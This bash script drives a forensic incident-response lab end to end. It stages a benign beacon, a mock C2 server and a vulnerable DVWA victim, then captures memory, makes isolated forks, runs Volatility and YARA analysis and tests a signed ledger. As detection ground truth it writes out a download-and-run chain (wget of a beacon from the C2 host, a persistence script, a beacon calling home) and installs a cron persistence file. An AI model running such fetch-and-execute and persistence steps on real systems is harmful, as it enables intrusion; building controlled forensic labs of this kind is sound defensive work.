#!/usr/bin/env bash
# Virtax Twin P0 one-command quickstart (runs on the boxd twin-a host).
#
#   VIRTAX_API=10.45.223.14 VIRTAX_API_KEY=$(cat ~/.virtax-api-key) ./scripts/p0-quickstart.sh
#
# Drives the real P0 loop end to end with the controlled benign scenario:
# build twin + benign beacon -> victim (DVWA pinned by digest) + mock C2 ->
# capture (provenance marker + #2966 guard) -> point-proof (memory-resumed on a fresh
# network) -> fork on a fresh network with --egress eth0=none -> in-fork AVML
# acquisition + hash + marker check ->
# Volatility 3 (vol5.py for the LA57 OCI guest) + YARA ground-truth analysis ->
# Ed25519 hash-chained ledger + signed checkpoint -> offline verify + tamper
# test -> negative-control forks (egress all + same-network egress none) ->
# cleanup. Raw stage JSON and logs stay in the case directory printed at the end.
set -euo pipefail

REPO="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$REPO"
export PATH="$HOME/.cargo/bin:$HOME/bin:$PATH"
export VIRTAX_API="${VIRTAX_API:-10.45.223.14}"
if [ -z "${VIRTAX_API_KEY:-}" ]; then
  VIRTAX_API_KEY="$(cat "$HOME/.virtax-api-key")"
  export VIRTAX_API_KEY
fi
VX="${VX:-$HOME/bin/vx}"
AVML="${AVML:-$HOME/bin/avml}"
VOL_PYTHON="${VOL_PYTHON:-$HOME/vol/bin/python}"
VOL5="${VOL5:-$HOME/evidence/vol5.py}"
VOL_BIN="${VOL_BIN:-$HOME/vol/bin/vol}"
ISF_OCI="${ISF_OCI:-$HOME/evidence/isf}"
TWIN="$REPO/target/release/twin"
RUN="$(date -u +%m%d%H%M%S)-$$"
CASE="${CASE_DIR:-$HOME/twin-cases/p0-$RUN}"
KEEP="${KEEP:-0}"

log() { printf '[%s] %s\n' "$(date -u +%FT%TZ)" "$*"; }
die() { log "FAIL: $*"; exit 1; }

[ -x "$VX" ] || die "vx not found at $VX"
[ -x "$AVML" ] || die "avml not found at $AVML"
[ -f "$VOL5" ] || die "vol5.py not found at $VOL5"
[ -d "$ISF_OCI" ] || die "OCI ISF dir not found at $ISF_OCI"
mkdir -p "$CASE"/{out,analysis,rows,logs,tamper,evidence}
STATE="$CASE/state.json"
LEDGER="$CASE/ledger.jsonl"
KEY="$CASE/case.key"
PUB="$CASE/case.pub"
CP="$CASE/checkpoint.json"
CASE_ID="p0-$RUN"

log "case dir: $CASE (case=$CASE_ID)"
log "repo=$REPO vx=$VX avml=$AVML api=$VIRTAX_API"

# ---------------------------------------------------------------------------
# 0. Build twin + benign beacon; 60 s steal probe
# ---------------------------------------------------------------------------
log "building twin (release)"
cargo build --release --quiet
[ -x "$TWIN" ] || die "twin binary missing after build"

if [ ! -x "$REPO/bin/beacon" ]; then
  log "building benign beacon (static linux/amd64 via docker)"
  docker build -q -t twin-beacon:p0 scenario/beacon >/dev/null
  CID=$(docker create twin-beacon:p0)
  mkdir -p "$REPO/bin"
  TMPB="$REPO/bin/.beacon.$$"
  rm -f "$TMPB"
  docker cp "$CID:/beacon" "$TMPB" >/dev/null
  docker rm "$CID" >/dev/null
  mv -f "$TMPB" "$REPO/bin/beacon"
  chmod 755 "$REPO/bin/beacon"
fi
BEACON="$REPO/bin/beacon"
BEACON_SHA="$(sha256sum "$BEACON" | cut -d' ' -f1)"
BEACON_SIZE="$(stat -c %s "$BEACON")"
log "beacon: $BEACON_SHA ($BEACON_SIZE bytes)"
file "$BEACON" > "$CASE/logs/beacon-file.txt" 2>&1 || true

log "60 s CPU steal probe"
read_cpu() { awk '/^cpu /{print $2,$3,$4,$5,$6,$7,$8,$9}' /proc/stat; }
B=$(read_cpu); T0=$(date +%s.%N)
taskset -c 0 sh -c 'end=$(( $(date +%s) + 60 )); while [ $(date +%s) -lt $end ]; do :; done'
T1=$(date +%s.%N); A=$(read_cpu)
python3 - "$B" "$A" "$T0" "$T1" > "$CASE/logs/steal.log" <<'PY'
import sys
b=list(map(int,sys.argv[1].split())); a=list(map(int,sys.argv[2].split()))
names=['user','nice','system','idle','iowait','irq','softirq','steal']
d=[a[i]-b[i] for i in range(8)]; tot=sum(d)
print("wall_s=%.2f total_ticks=%d"%(float(sys.argv[4])-float(sys.argv[3]),tot))
for n,v in zip(names,d): print("  %-8s %8d  %6.2f%%"%(n,v,100.0*v/tot if tot else 0))
PY
STEAL_PCT=$(awk '/steal/{gsub("%","",$3); print $3}' "$CASE/logs/steal.log" | tail -1)
log "steal=${STEAL_PCT}%"

# ---------------------------------------------------------------------------
# 1. Case key + ledger
# ---------------------------------------------------------------------------
"$TWIN" keygen --out "$CASE/case" | tee "$CASE/logs/keygen.log"
"$TWIN" ledger init --ledger "$LEDGER" --case "$CASE_ID" --key "$KEY" --actor twin-cli \
  --payload "{\"scenario\":\"twin-controlled-v1\",\"label\":\"controlled scenario - benign beacon, mock C2, no real malware\",\"cluster_version\":\"0.1.26\",\"host\":\"twin-a\",\"run\":\"$RUN\"}" \
  | tee "$CASE/logs/ledger-init.log"

# ---------------------------------------------------------------------------
# 2. Networks, mock C2, victim (DVWA pinned by digest), scenario setup
# ---------------------------------------------------------------------------
VICTIM_NET=$("$VX" network create --name "p0-victim-$RUN" --json | jq -r .id)
OPEN_NET=$("$VX" network create --name "p0-open-$RUN" --json | jq -r .id)
ISO_NET_NAME="p0-iso-$RUN"
log "networks: victim=$VICTIM_NET open=$OPEN_NET iso=$ISO_NET_NAME (to be created by twin fork)"

C2_DISK=$("$VX" disk from-image python:3.12-slim --name "p0-c2-img-$RUN" --json | jq -r .id)
"$VX" disk wait "$C2_DISK" >/dev/null
C2_MACHINE=$("$VX" machine create "$C2_DISK" --name "p0-c2-$RUN" --cpus 1 --memory 512M \
  --net "eth0=$OPEN_NET" --egress eth0=none --wait --json -- python3 -c "import time; time.sleep(1000000)" | jq -r .id)
C2_IP=$("$VX" machine get "$C2_MACHINE" --json | jq -r '.shape.devices[] | select(.kind=="net" and .name=="eth0") | .address')
"$VX" machine fs write "$C2_MACHINE" /tmp/mock_c2.py --input scenario/mock_c2/mock_c2.py --mode 644 >/dev/null
"$VX" machine exec "$C2_MACHINE" -- bash -c 'nohup python3 /tmp/mock_c2.py --host 0.0.0.0 --port 4444 --log /tmp/mock_c2.jsonl >/tmp/mock_c2.out 2>&1 & sleep 0.5; python3 -c "import socket; s=socket.create_connection((\"127.0.0.1\",4444),2); s.sendall(b\"PING\n\"); print(s.recv(64))"' \
  | tee "$CASE/logs/mock-c2-start.log"
C2_LINES_BEFORE=$("$VX" machine exec "$C2_MACHINE" -- bash -c 'wc -l < /tmp/mock_c2.jsonl 2>/dev/null || echo 0' | tr -d ' ')
log "mock C2: $C2_MACHINE ip=$C2_IP:4444 (net $OPEN_NET), log lines after PING=$C2_LINES_BEFORE"

VICTIM_IMAGE="vulnerables/web-dvwa@sha256:dae203fe11646a86937bf04db0079adef295f426da68a92b40e3b181f337daa7"
VICTIM_DISK=$("$VX" disk from-image "$VICTIM_IMAGE" --name "p0-victim-img-$RUN" --json | jq -r .id)
"$VX" disk wait "$VICTIM_DISK" >/dev/null
VICTIM_MACHINE=$("$VX" machine create "$VICTIM_DISK" --name "p0-victim-$RUN" --cpus 2 --memory 2G \
  --net "eth0=$VICTIM_NET" --egress eth0=all --wait --json | jq -r .id)
VICTIM_IP=$("$VX" machine get "$VICTIM_MACHINE" --json | jq -r '.shape.devices[] | select(.kind=="net" and .name=="eth0") | .address')
log "victim: $VICTIM_MACHINE ip=$VICTIM_IP image=$VICTIM_IMAGE"

for pair in "p0_wait_http.sh:$REPO/scenario/harness/p0_wait_http.sh:755" "p0_victim_boot_fix.sh:$REPO/scenario/harness/p0_victim_boot_fix.sh:755" "beacon:$REPO/bin/beacon:755" "persistence.sh:$REPO/scenario/persistence/persistence.sh:755" "twin-beacon.cron:$REPO/scenario/persistence/twin-beacon.cron:644" "p0_victim_setup.sh:$REPO/scenario/harness/p0_victim_setup.sh:755" "p0_victim_state.sh:$REPO/scenario/harness/p0_victim_state.sh:755"; do
  name="${pair%%:*}"; rest="${pair#*:}"; path="${rest%:*}"; mode="${rest##*:}"
  "$VX" machine fs write "$VICTIM_MACHINE" "/tmp/$name" --input "$path" --mode "$mode" >/dev/null
done
"$VX" machine exec "$VICTIM_MACHINE" -- bash /tmp/p0_victim_boot_fix.sh | tee "$CASE/logs/victim-boot-fix.log"
"$VX" machine exec "$VICTIM_MACHINE" -- bash /tmp/p0_wait_http.sh | tee "$CASE/logs/victim-app-wait.log"
"$VX" machine exec "$VICTIM_MACHINE" --env "C2_HOST=$C2_IP" --env "C2_PORT=4444" -- bash /tmp/p0_victim_setup.sh | tee "$CASE/logs/victim-setup.log"
sleep 2
"$VX" machine exec "$VICTIM_MACHINE" -- bash /tmp/p0_victim_state.sh > "$CASE/logs/victim-state-before.txt" 2>&1 || true

# ---------------------------------------------------------------------------
# 3. capture -> fork (fresh network, egress none) -> acquire -> analyze
# ---------------------------------------------------------------------------
log "twin capture (plants provenance marker, waits, pins, seals point.captured)"
"$TWIN" capture --machine "$VICTIM_MACHINE" --name incident-1 --ledger "$LEDGER" --key "$KEY" --actor twin-cli \
  --state "$STATE" --vx "$VX" --json > "$CASE/stage-capture.json"
POINT_ID=$(jq -r .point_id "$CASE/stage-capture.json")
CAP_MS=$(jq -r .capture_pause_ms "$CASE/stage-capture.json")
READY_MS=$(jq -r .point_ready_ms "$CASE/stage-capture.json")
log "point: $POINT_ID capture_pause_ms=$CAP_MS point_ready_ms=$READY_MS marker=$(jq -r .marker_token "$CASE/stage-capture.json")"

log "twin point-proof (proves the point resumes captured memory on a fresh network; refuses cold fallback)"
"$TWIN" point-proof --point "$POINT_ID" --network "p0-proof-$RUN" --case "$CASE" \
  --ledger "$LEDGER" --key "$KEY" --actor twin-cli --state "$STATE" --vx "$VX" --json \
  > "$CASE/stage-point-proof.json"
log "point-proof: memory_resumed=$(jq -r .memory_resumed "$CASE/stage-point-proof.json") proof_ok=$(jq -r .proof_ok "$CASE/stage-point-proof.json") teardown_ok=$(jq -r .teardown_ok "$CASE/stage-point-proof.json")"
jq -e '.memory_resumed == true and .proof_ok == true and .teardown_ok == true' "$CASE/stage-point-proof.json" >/dev/null || die "point-proof did not prove memory resume"

log "twin fork acq-1 on fresh network $ISO_NET_NAME --egress eth0=none"
"$TWIN" fork --point "$POINT_ID" --name acq-1 --network "$ISO_NET_NAME" --egress eth0=none \
  --probe-port 80 --probe-path /login.php \
  --check-peer "$VICTIM_IP:80" --check-peer "$C2_IP:4444" \
  --ledger "$LEDGER" --key "$KEY" --actor twin-cli --state "$STATE" --vx "$VX" --json > "$CASE/stage-fork.json"
FORK_ID=$(jq -r .twin_id "$CASE/stage-fork.json")
log "fork: $FORK_ID start_latency_ms=$(jq -r .start_latency_ms "$CASE/stage-fork.json") iso=$(jq -c .isolation_checks "$CASE/stage-fork.json")"
jq -e '.isolation_checks.dns_example_com | startswith("FAIL")' "$CASE/stage-fork.json" >/dev/null || die "acq-1 DNS unexpectedly resolved"
jq -e '.isolation_checks["tcp_1.1.1.1:80"] == "FAIL"' "$CASE/stage-fork.json" >/dev/null || die "acq-1 reached 1.1.1.1:80"
jq -e '.isolation_checks.local_service | startswith("OK")' "$CASE/stage-fork.json" >/dev/null || die "acq-1 local service not OK"
jq -e ".isolation_checks[\"peer_${VICTIM_IP}:80\"] == \"FAIL\"" "$CASE/stage-fork.json" >/dev/null || die "acq-1 reached original victim"
jq -e ".isolation_checks[\"peer_${C2_IP}:4444\"] == \"FAIL\"" "$CASE/stage-fork.json" >/dev/null || die "acq-1 reached mock C2"

log "twin acquire (AVML inside the fork, copy-out, hash, marker check)"
"$TWIN" acquire --fork "$FORK_ID" --tool avml --out "$CASE/out" --avml "$AVML" \
  --state "$STATE" --ledger "$LEDGER" --key "$KEY" --actor twin-cli --vx "$VX" --json > "$CASE/stage-acquire.json"
jq -e '.provenance_marker_ok == true and .hash_match == true' "$CASE/stage-acquire.json" >/dev/null || die "acquisition refused/failed"
DUMP="$CASE/out/mem.lime"
log "dump: $(jq -r .size_bytes "$CASE/stage-acquire.json") bytes sha256=$(jq -r .sha256_out_of_fork "$CASE/stage-acquire.json") avml=$(jq -r .tool_version "$CASE/stage-acquire.json") wall_ms=$(jq -r .wall_ms "$CASE/stage-acquire.json") marker_occ=$(jq -r .marker_occurrences "$CASE/stage-acquire.json") la57_lines=$(jq -r .la57_lines "$CASE/stage-acquire.json")"

log "twin analyze (vol5.py LA57 + YARA, ground-truth expectations)"
"$TWIN" analyze --dump "$DUMP" --path oci --isf "$ISF_OCI" \
  --vol-python "$VOL_PYTHON" --vol5 "$VOL5" --vol-bin "$VOL_BIN" \
  --rules scenario/rules/twin_beacon.yar --out "$CASE/analysis" \
  --expect-banner "Linux version 6.18.66" \
  --expect-pslist "/opt/beacon/beacon" --expect-pslist "apache2" \
  --expect-bash "wget -qO /tmp/beacon http://${C2_IP}:4444/beacon" \
  --expect-bash "bash /tmp/persistence.sh" \
  --expect-bash "/opt/beacon/beacon --host ${C2_IP} --port 4444" \
  --expect-sockstat "SYN_SENT" --expect-sockstat "$C2_IP" --expect-sockstat "4444" \
  --malfind-expected empty \
  --expect-yara-rule Twin_Benign_Beacon_Strings \
  --expect-yara-string "TWIN_BENIGN_BEACON_MARKER_7f3a9c" \
  --min-pslist-rows 5 \
  --ledger "$LEDGER" --key "$KEY" --actor twin-cli --state "$STATE" --point "$POINT_ID" --json > "$CASE/stage-analyze.json" \
  || die "twin analyze failed (see $CASE/stage-analyze.json and $CASE/analysis/)"
jq -e '.findings.ground_truth_match == true' "$CASE/stage-analyze.json" >/dev/null || die "ground truth did not match"
log "analysis: vol=$(jq -r .volatility_version "$CASE/stage-analyze.json") wall_ms=$(jq -r .wall_ms "$CASE/stage-analyze.json") peak_rss_kb=$(jq -r .peak_rss_kb "$CASE/stage-analyze.json") yara_hits=$(jq -r .findings.yara_string_hits "$CASE/stage-analyze.json") gt=$(jq -r .findings.ground_truth_match "$CASE/stage-analyze.json")"

# ---------------------------------------------------------------------------
# 4. Controls: negative-control forks (egress all + same-network egress none),
#    mock C2 reachability, original untouched, provenance refusal on C2 dump
# ---------------------------------------------------------------------------
log "control fork open-1 (same point, mock-C2 network, --egress eth0=all)"
"$TWIN" fork --point "$POINT_ID" --name open-1 --network "p0-open-$RUN" --reuse-network \
  --egress eth0=all --allow-non-none --probe-port 80 --probe-path /login.php \
  --check-peer "$VICTIM_IP:80" --check-peer "$C2_IP:4444" \
  --ledger "$LEDGER" --key "$KEY" --actor twin-cli --state "$STATE" --vx "$VX" --json > "$CASE/stage-fork-open.json"
OPEN_ID=$(jq -r .twin_id "$CASE/stage-fork-open.json")
log "open-1: $OPEN_ID iso=$(jq -c .isolation_checks "$CASE/stage-fork-open.json")"
jq -e '.isolation_checks.dns_example_com | startswith("OK")' "$CASE/stage-fork-open.json" >/dev/null || die "open-1 DNS failed (no internet?)"
jq -e '.isolation_checks["tcp_1.1.1.1:80"] == "OK"' "$CASE/stage-fork-open.json" >/dev/null || die "open-1 could not reach internet"
jq -e ".isolation_checks[\"peer_${C2_IP}:4444\"] == \"OK\"" "$CASE/stage-fork-open.json" >/dev/null || die "open-1 could not reach same-network mock C2"
jq -e ".isolation_checks[\"peer_${VICTIM_IP}:80\"] == \"FAIL\"" "$CASE/stage-fork-open.json" >/dev/null || die "open-1 reached original victim across networks"

log "same-network probe r1b (mock-C2 network, --egress eth0=none)"
"$TWIN" fork --point "$POINT_ID" --name r1b --network "p0-open-$RUN" --reuse-network \
  --egress eth0=none --probe-port 80 --probe-path /login.php \
  --check-peer "$VICTIM_IP:80" --check-peer "$C2_IP:4444" \
  --ledger "$LEDGER" --key "$KEY" --actor twin-cli --state "$STATE" --vx "$VX" --json > "$CASE/stage-fork-r1b.json"
R1B_ID=$(jq -r .twin_id "$CASE/stage-fork-r1b.json")
log "r1b: $R1B_ID iso=$(jq -c .isolation_checks "$CASE/stage-fork-r1b.json")"
jq -e '.isolation_checks.dns_example_com | startswith("FAIL")' "$CASE/stage-fork-r1b.json" >/dev/null || die "r1b DNS unexpectedly resolved"
jq -e ".isolation_checks[\"peer_${C2_IP}:4444\"] == \"OK\"" "$CASE/stage-fork-r1b.json" >/dev/null || die "r1b did not reach same-network mock C2"

sleep 5
"$VX" machine exec "$C2_MACHINE" -- bash -c 'cat /tmp/mock_c2.jsonl 2>/dev/null || true' > "$CASE/logs/mock-c2-log.jsonl" 2>&1 || true
C2_LINES=$(wc -l < "$CASE/logs/mock-c2-log.jsonl" | tr -d ' ')
C2_BEACON_LINES=$(grep -c "TWIN-BENIGN-BEACON" "$CASE/logs/mock-c2-log.jsonl" || true)
log "mock C2 logged $C2_LINES connection(s) total ($C2_BEACON_LINES beacon protocol lines; before forks=$C2_LINES_BEFORE)"
[ "$C2_LINES" -gt "$C2_LINES_BEFORE" ] || die "mock C2 logged no new connections from same-network forks"
[ "$C2_BEACON_LINES" -ge 1 ] || die "mock C2 saw no beacon protocol lines from same-network forks"

# original untouched
"$VX" machine exec "$VICTIM_MACHINE" -- bash /tmp/p0_victim_state.sh > "$CASE/logs/victim-state-after.txt" 2>&1 || true
grep -q " 200 " "$CASE/logs/victim-state-after.txt" || die "original victim HTTP health not 200 after forks"
grep -q "twin-provenance-" "$CASE/logs/victim-state-after.txt" || die "original marker file missing"
"$VX" machine get "$VICTIM_MACHINE" --json > "$CASE/victim-after.json"

# #2966 guard negative test: dump of another machine must be refused
log "provenance guard negative test: marker-check on a dump of the mock C2 machine"
"$VX" machine fs write "$C2_MACHINE" /tmp/avml --input "$AVML" --mode 755 >/dev/null
"$VX" machine exec "$C2_MACHINE" -- /tmp/avml acquire --source /proc/kcore /mem-c2.lime >/dev/null 2>&1
"$VX" machine fs read "$C2_MACHINE" /mem-c2.lime --output "$CASE/out/c2.lime" >/dev/null
C2_DUMP_SHA=$(sha256sum "$CASE/out/c2.lime" | cut -d' ' -f1)
set +e
"$TWIN" marker-check --dump "$CASE/out/c2.lime" --state "$STATE" --machine "$VICTIM_MACHINE" --json > "$CASE/stage-marker-check-c2.json"
MC_RC=$?
set -e
log "marker-check on C2 dump: rc=$MC_RC ok=$(jq -r .provenance_marker_ok "$CASE/stage-marker-check-c2.json") target_occ=$(jq -r .marker_occurrences "$CASE/stage-marker-check-c2.json") sha256=$C2_DUMP_SHA"
[ "$MC_RC" = "5" ] || die "provenance guard did not refuse the C2 dump (rc=$MC_RC)"
rm -f "$CASE/out/c2.lime"

# ---------------------------------------------------------------------------
# 5. Ledger checkpoint (covers every entry incl. controls), offline verify, tamper + truncation tests
# ---------------------------------------------------------------------------
"$TWIN" ledger checkpoint --ledger "$LEDGER" --key "$KEY" --out "$CP" --json > "$CASE/checkpoint-stage.json"
"$TWIN" verify --ledger "$LEDGER" --pubkey "@$PUB" --checkpoint "$CP" | tee "$CASE/logs/verify-clean.txt"
"$TWIN" verify --ledger "$LEDGER" --pubkey "@$PUB" --checkpoint "$CP" --json > "$CASE/verify-clean.json"

python3 - "$LEDGER" "$CASE/tamper/ledger.jsonl" "$CASE/tamper/ledger-truncated.jsonl" <<'PY'
import json, sys
src, dst, trunc = sys.argv[1:4]
lines = open(src).read().splitlines()
out = []
target_line = target_seq = None
for i, line in enumerate(lines):
    e = json.loads(line)
    if e.get("kind") == "acquisition":
        h = e["payload"]["sha256_out_of_fork"]
        e["payload"]["sha256_out_of_fork"] = ("0" if h[0] != "0" else "1") + h[1:]
        target_line = i + 1
        target_seq = e["seq"]
        line = json.dumps(e, separators=(",", ":"), sort_keys=True)
    out.append(line)
open(dst, "w").write("\n".join(out) + "\n")
open(trunc, "w").write("\n".join(lines[:-1]) + "\n")
json.dump({"tampered_line": target_line, "tampered_seq": target_seq}, open(dst + ".meta.json", "w"))
PY
set +e
"$TWIN" verify --ledger "$CASE/tamper/ledger.jsonl" --pubkey "@$PUB" --checkpoint "$CP" --json > "$CASE/verify-tamper.json" 2> "$CASE/logs/verify-tamper.err"
TAMPER_RC=$?
"$TWIN" verify --ledger "$CASE/tamper/ledger-truncated.jsonl" --pubkey "@$PUB" --checkpoint "$CP" --json > "$CASE/verify-trunc.json" 2> "$CASE/logs/verify-trunc.err"
TRUNC_RC=$?
set -e
TAMPER_LINE=$(jq -r .failure.line "$CASE/verify-tamper.json")
TAMPER_SEQ=$(jq -r .failure.seq "$CASE/verify-tamper.json")
TAMPER_CODE=$(jq -r .failure.code "$CASE/verify-tamper.json")
EXPECT_LINE=$(jq -r .tampered_line "$CASE/tamper/ledger.jsonl.meta.json")
EXPECT_SEQ=$(jq -r .tampered_seq "$CASE/tamper/ledger.jsonl.meta.json")
TRUNC_CODE=$(jq -r .failure.code "$CASE/verify-trunc.json")
log "tamper: rc=$TAMPER_RC line=$TAMPER_LINE seq=$TAMPER_SEQ code=$TAMPER_CODE (expected line=$EXPECT_LINE seq=$EXPECT_SEQ)"
log "truncation: rc=$TRUNC_RC code=$TRUNC_CODE"
[ "$TAMPER_RC" = "1" ] || die "tampered ledger must fail verify (rc=$TAMPER_RC)"
[ "$TAMPER_LINE" = "$EXPECT_LINE" ] && [ "$TAMPER_SEQ" = "$EXPECT_SEQ" ] || die "tamper did not fail at the exact entry"
[ "$TAMPER_CODE" = "payload_hash_mismatch" ] || die "unexpected tamper code $TAMPER_CODE"
[ "$TRUNC_RC" = "1" ] && [ "$TRUNC_CODE" = "tail_truncation" ] || die "truncation not detected (rc=$TRUNC_RC code=$TRUNC_CODE)"
log "tamper test PASS at exact line/seq; truncation PASS"

# ---------------------------------------------------------------------------
# 6. Cleanup vx resources (keep the case dir + dump on the host)
# ---------------------------------------------------------------------------
"$VX" machine list --json > "$CASE/logs/machines-before-cleanup.json" 2>&1 || true
"$VX" point list --json > "$CASE/logs/points-before-cleanup.json" 2>&1 || true
"$VX" cluster pool > "$CASE/logs/pool-before-cleanup.txt" 2>&1 || true
if [ "$KEEP" != "1" ]; then
  log "cleanup: removing vx machines, point, networks"
  for m in "$OPEN_ID" "$R1B_ID" "$FORK_ID" "$VICTIM_MACHINE" "$C2_MACHINE"; do
    "$VX" machine stop --force --wait "$m" >/dev/null 2>&1 || true
    "$VX" machine remove --disks all "$m" >/dev/null 2>&1 || true
  done
  "$VX" point remove "$POINT_ID" >/dev/null 2>&1 || true
  ISO_NET_ID=$("$VX" network list --json | jq -r --arg n "$ISO_NET_NAME" '.networks[] | select(.name==$n) | .id' | head -1)
  for n in "$VICTIM_NET" "$OPEN_NET" "${ISO_NET_ID:-}"; do
    [ -n "$n" ] && "$VX" network remove "$n" >/dev/null 2>&1 || true
  done
else
  log "KEEP=1: leaving vx machines/point in place"
fi
"$VX" machine list > "$CASE/logs/machines-after-cleanup.txt" 2>&1 || true
"$VX" point list > "$CASE/logs/points-after-cleanup.txt" 2>&1 || true
"$VX" disk list > "$CASE/logs/disks-after-cleanup.txt" 2>&1 || true
"$VX" cluster pool > "$CASE/logs/pool-after-cleanup.txt" 2>&1 || true

# ---------------------------------------------------------------------------
# 7. Emit evidence bundle
# ---------------------------------------------------------------------------
python3 scripts/p0_emit_evidence.py "$CASE" --steal-pct "$STEAL_PCT" --beacon-sha "$BEACON_SHA" --beacon-size "$BEACON_SIZE" --c2-dump-sha "$C2_DUMP_SHA" --c2-lines "$C2_LINES" \
  | tee "$CASE/logs/emit.log"

log "P0 quickstart complete"
log "CASE_DIR=$CASE"
log "LEDGER=$LEDGER"
log "PUBKEY=$PUB"
log "CHECKPOINT=$CP"
log "DUMP=$DUMP"
